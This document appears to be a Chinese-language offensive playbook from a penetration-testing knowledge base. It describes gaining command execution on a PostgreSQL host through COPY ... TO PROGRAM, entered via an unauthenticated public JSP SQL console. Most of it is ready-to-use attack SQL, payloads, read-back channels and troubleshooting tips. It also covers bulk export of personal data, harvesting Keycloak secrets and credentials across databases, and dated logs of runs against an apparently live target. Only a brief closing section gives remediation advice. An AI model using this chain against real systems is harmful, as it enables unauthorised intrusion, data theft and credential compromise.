# PostgreSQL 超级用户 COPY … TO PROGRAM → 数据库主机命令执行
（入口：公网未授权 JSP SQL 控制台 / JDBC 转发页）

## 0. 适用面与前置条件

- 目标：PostgreSQL（本条实测 9.6.24），并且拿到的是**超级用户**（`rolsuper = t`）。
- 版本差异：PG 9.6 及更早，`COPY ... PROGRAM` 只要求超级用户；PG 11+ 改为需要超级用户或 `pg_execute_server_program` 角色成员。
- 网络：能连 5432；**连不上也没关系** —— 只要应用里有把 SQL 送进 JDBC 的入口（JSP/JDBC 转发页、SQL 控制台、ORM 的 runtimeService 一类通用分发器），同一条 SQL 照样生效。
- 入口凭据：**可以完全不要**。本条多次实战其中几次就是公网直连到一个无鉴权的 JSP，页面自己把库主机/库名/账号/角色权限吐出来。
- 不需要：UDF 动态库、`lo_import`、重启数据库、文件写权限。

## 0.1 第一种入口：公网未授权 JSP SQL 控制台（零凭据）

特征（按这个特征去扫/找）：

| 观察 | 说明 |
|---|---|
| 路径 `/<APP_CTX>/<name>.jsp` | name 常为 8 位随机串、`db`、`sql`、`test`、`query`、`conn` 之类；属应用部署遗留的"DB 连通性测试页"。实测同一上下文内可有多份（如 `zzdb4197.jsp` 与 `zzdb4197b.jsp`），字母/数字变体都要扫。 |
| `GET` 不带任何参数就 200 | 响应头常见 `X-Powered-By: JSP/2.3`，正文极短（几百字节），内容形如 `CONNECTED <db>` |
| 正文形如 `CONNECTED USER=<u> DB=<db> VER=PostgreSQL … ROLE=<r> super=t createdb=t createrole=t` | **页面主动回显连接信息**，等于一次免费的指纹+权限确认 |
| 提交方式 | 实测两种：① `POST` form-urlencoded，参数名 `q`（body: `q=SELECT 1`）；② `GET` 双参数 `?db=<库名>&q=<SQL>`。页面把 `Statement.execute*` 的 ResultSet 拼成 `COL=VAL` 行，末尾附 `ROWS=n`；非查询语句回 `UPDATED=n` |

命中后不要急着找别的入口——这个页面就是一条稳定的"无交互 psql"。

## 1. 确认身份与超级用户（第一道判据）

```sql
SELECT 'USER='||current_user||' DB='||current_database()||' SUPER='||(SELECT rolsuper FROM pg_roles WHERE rolname=current_user)||' RECOVERY='||pg_is_in_recovery()||' DDIR='||current_setting('data_directory');
```

或单行管道形态（GET 入口最省请求）：

```sql
SELECT current_user,current_database(),version(),current_setting('is_superuser'),inet_server_addr(),inet_server_port()
```

期望回显形态（JSP 控制台版，单行拼接最稳）：

```
USER=dba DB=<DB_NAME> SUPER=true RECOVERY=false DDIR=/data/main
ROWS=1
```

psql 直连版则是多列表格：

```
 current_user | current_database | version
 <user>       | <DB_NAME>        | PostgreSQL 9.6.24 on x86_64-pc-linux-gnu, ...
```

判断：

- `super=t` / `is_superuser=on` → 继续。
- `super=f` → 本条路线直接判死，不要试 `COPY ... PROGRAM`，会得到 `ERROR: must be superuser to COPY to or from a program`。
- `RECOVERY=false`（`pg_is_in_recovery()` 返回 `f`）才能在主库上写文件；备库先别折腾。

## 2. 执行命令（一条 SQL 多命令，减少请求数）

```sql
COPY (SELECT '') TO PROGRAM 'id > /data/main/x.txt 2>&1; hostname >> /data/main/x.txt; uname -a >> /data/main/x.txt; whoami >> /data/main/x.txt';
```

要点：

- 语法是 **`COPY (SELECT '') TO PROGRAM`**，把 `TO` 写成 `FROM` 是另一个方向（读命令输出），写命令必须用 `TO`。
- 命令由 `/bin/sh -c` 执行，`;`、`|`、`>`、`>>`、`$()` 全部可用。
- 输出**不会**出现在 SQL 响应里，必须写文件后第二步读回。
- 成功判据：JSP 控制台回 `UPDATED=0`（psql 直连回 `COPY 0`），**且没有任何 ERROR**。

## 3. 回读输出（两种通道）

### 3.1 COPY FROM PROGRAM（不依赖 data_directory 知识，权限最宽）

```sql
CREATE TEMP TABLE x_cmd(line text);
COPY x_cmd FROM PROGRAM 'cat /data/main/x.txt';
SELECT line FROM x_cmd;
```

### 3.2 pg_read_file（相对 data_directory）

```sql
SHOW data_directory;              -- 例：/data/main
SELECT pg_read_file('x.txt');     -- 读 /data/main/x.txt
```

注意：`pg_read_file` **只接受相对 data_directory 的路径**，传绝对路径会被 PG 直接拒绝；要读任意路径就用 `COPY ... FROM PROGRAM 'cat <abs>'`。

## 4. 实测回显（脱敏）

```
USER=<user> DB=<DB_NAME> SUPER=true RECOVERY=false DDIR=/data/main
ROWS=1

>>> COPY (SELECT '') TO PROGRAM 'id > /data/main/x.txt 2>&1; hostname >> …; uname -a >> …; whoami >> …'
UPDATED=0            （psql 直连时为 COPY 0；均无 ERROR）

>>> SELECT pg_read_file('x.txt')
uid=106(postgres) gid=113(postgres) grupos=113(postgres),112(ssl-cert)
<DB_HOSTNAME>
Linux <DB_HOSTNAME> 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 x86_64 GNU/Linux
postgres
```

结论：命令以 **postgres** 身份在**数据库主机**真实执行，完成"数据库权限 → 主机命令执行"的升级。

## 5. 没有直连 5432 时：走应用侧 JDBC 转发

```
公网 <TARGET> 反代 → 应用主机 <APP_HOST> 上的 JSP（部署时自带的 DB 查询/连通性页）
   → JSP 内 DriverManager.getConnection(...) → 内网 <DB_IP>:5432/<DB_NAME>
   → 把提交的 SQL 丢给 Statement.execute，把 ResultSet 逐行拼回 HTTP 响应
```

复用姿势：

1. 在应用主机上（或从已读到的部署包里）找 `*db*.jsp` / `test*.jsp` / `sql*.jsp` 的页面——这类"运维遗留查询页"极常见，且往往不带鉴权。
2. 先 `SELECT 1` 验证通道（GET 与 POST 两种都试），再跑第 1 步的身份查询。
3. 之后每条命令都拆成"执行 + 读回"两次请求。
4. 若页面只支持单语句，就把多命令写在一个 `TO PROGRAM` 字符串里（第 2 步那样），再把整个结果一次读回。
5. 同一套 WaveMaker/WildFly 部署里常并存多份同类 JSP（不同上下文/不同随机名），扫到一份就够。

## 6. 判据汇总

| 观察 | 判定 |
|---|---|
| `super=t` + `UPDATED=0`/`COPY 0` 无报错 | 命令已执行 |
| 读回文件里有 `uid=…(postgres)` | 确认是数据库进程身份、确认在 DB 主机 |
| `SHOW data_directory` 有返回值 | 可用 `pg_read_file` 通道 |
| 两次独立命令都能回显 | 通道稳定，可当常规 shell 用（无交互，需每次写文件） |
| 建表/UPDATE/DELETE/DROP 的 `UPDATED=n` 与回读一致 | 匿名写能力成立（可篡改生产数据） |

## 7. 常见失败原因

1. `ERROR: must be superuser to COPY to or from a program`
   → 账号不是超级用户；PG 11+ 还应检查 `pg_has_role(current_user,'pg_execute_server_program','member')`。改走其它面（应用层、文件读），不要硬试。
2. `ERROR: program "..." failed` / `could not execute command`
   → 目标机 AppArmor/SELinux 限制 postgres 执行；或 `COPY TO PROGRAM` 被安全加固 patch 掉。
3. `UPDATED=0` 返回但读回文件不存在/为空
   → 命令写到了容器内不同的挂载命名空间、或 `/tmp` 只读；换到 `data_directory` 下。
4. `pg_read_file` 报 `could not open file` / 绝对路径被拒
   → 该函数只能读 data_directory 相对路径（且不能 `..` 穿越）；先 `SHOW data_directory`，或改用 `COPY ... FROM PROGRAM 'cat 绝对路径'`。
5. 建表被拒 `permission denied for schema public`
   → 用临时表：`CREATE TEMP TABLE t(line text); COPY t FROM PROGRAM ...; SELECT * FROM t;`。
6. 命令里带引号/美元符被 SQL 层吃掉
   → 整个 shell 命令是一层单引号字符串；命令内需要单引号时用 `''` 转义，或改用双引号与 `$'...'`。
7. 走 JSP 转发页时返回空/报错
   → 页面可能只允许 SELECT（对非 SELECT 做了前缀过滤）：试 `COPY` 是否被拦；被拦就只用 `pg_read_file` 读文件，或另找执行入口。
8. GET 传 SQL 报错/被截断
   → 必须 URL-encode（`--data-urlencode`），`+`、`&`、空格、引号都要编码；超长 SQL 改用 POST。

## 8. 拿到的能力边界（如实记录）

- 得到的是**数据库主机上 postgres 用户的非交互命令执行**，不是 root。
- 无法保持交互式 shell：每条命令都要"写文件 → 读回"，需自己封装循环。
- 通常能顺手拿到的下一跳：`~postgres/.pgpass`、其它库口令、应用源码、`.pg_hba.conf`、本机 ssh 私钥，以及挂载进来的应用目录——但不要跨到未验证的结论。

## 9. 数据面与跨库（同一入口的横向价值）

同一份 `q` 通道不做任何提权就能整库导出，实测规模量级：

- 全库 **66 张业务表**；
- `personas` 约 **16,407 行**、`solicitudes` 约 **26,255 行**、`auditoria` 约 **57.7 GB**；
- `usuarios` 18 行口令字段为**无盐 SHA-256**（离线还原见知识库 `postgres-app-users-unsalted-sha256-hash-offline-crack`，id 520）。

导出姿势：`SELECT a||'|'||b FROM t ORDER BY id`（单列拼接 + 行分隔，避免 JSP 多列截断），必要时加 `LIMIT/OFFSET` 分批；大表（auditoria 级）只取样证明可达，不要拖全量。

**跨库（重要，一个入口吃整实例）**：入口带 `db=<库名>` 参数时可直接切换所连数据库，无需换凭据。实测 `has_database_privilege(current_user,'bmv','CREATE') / ('bmv_old','CREATE') / ('keycloak','CREATE')` 三库均返回 `t`，配合 superuser ⇒ 可跨库任意读写。Keycloak 库（认证中心）同样可匿名读：`db=keycloak&q=SELECT current_database(),current_user,(SELECT count(*) FROM realm),(SELECT count(*) FROM client)` → `keycloak|<user>|2|14`，可进一步导出 realm/client secret 与全部用户凭据表（详见知识库 `keycloak-db-secret-harvest-via-unauth-jsp-sql-console-copy-t`，id 815）。

## 10. 复核记录

- 2026-11-08，finding#165：先从 WildFly 部署包 `hiberDB.properties` 还原 JDBC 口令（id 516），再经应用侧 JSP 执行，`COPY 0` + `COPY FROM PROGRAM` 回读 postgres 身份。
- 2026-11-09，task#9 / finding#452：**完全零凭据**从公网直接 GET 该 JSP（200 + JSP/2.3 + `CONNECTED … ROLE=<user> super=t`），POST `q=` 跑 `COPY … TO PROGRAM` → `UPDATED=0` → `pg_read_file` 回读 `uid=106(postgres)`，两次通道均稳定复现。
- 2026-11-09，task#1 / finding#727：同应用上下文下的 **`zzdb4197b.jsp`**，走 **GET 双参数** `?db=<库>&q=<SQL>`，零 Cookie/Authorization 即回 `CONNECTED bmv` / `ROWS=1`；确认 `current_user=dba`、`is_superuser=on`、DB 主机 `<DB_IP>:5432`、PG 9.6.24；对自建 `zz_p21713` 探针表完成 CREATE/INSERT/UPDATE/DELETE/DROP 全链路（`UPDATED=1/0` + 回读一致，测试后已 DROP，`to_regclass=GONE` 零残留）；`db=bmv_old` 验证三库 CREATE 权限均 `t`，`db=keycloak` 读得 `realm=2 / client=14`；`COPY (SELECT …) TO PROGRAM 'id > …; cat > …'` → `pg_read_file` 回读 `uid=106(postgres) gid=113(postgres) …`，随后 `TO PROGRAM 'rm -f …'` 清理，`pg_ls_dir('.') LIKE 'zz_%'` 计数 0。另旁证：同应用服务器上 WaveMaker `hiberDB.json`（ORM 命名 HQL）也以 `dba` 连同一 PG（`pg_stat_activity` 中 app→DB 的会话 usename 全为 dba，含 Hibernate 生成 SQL `select tokens0_.tokenid … from tokens`），与 JSP 侧是同一 dba 身份的两个匿名原语。

## 11. 处置建议（防守方视角，便于报告）

1. 下线/删除应用上下文下所有遗留查询页（`*db*.jsp` / `sql*.jsp` / `test*.jsp` / 8 位随机名 `.jsp`），含字母数字变体。
2. 应用侧数据库账号由 superuser（dba/postgres）降为最小权限角色；禁用应用账号的 `COPY ... PROGRAM` / `pg_read_file` / `lo_import`。
3. 反向代理/WAF 层阻断 `*.jsp` 带 `q=` / `db=` SQL 特征的请求，并审计该页历史访问日志。
4. 轮换同实例上 Keycloak 及其它库中的 secret/凭据（该通道可全量读取）。
5. 检查 PG 数据目录下遗留的探针文件，评估此前被滥用程度。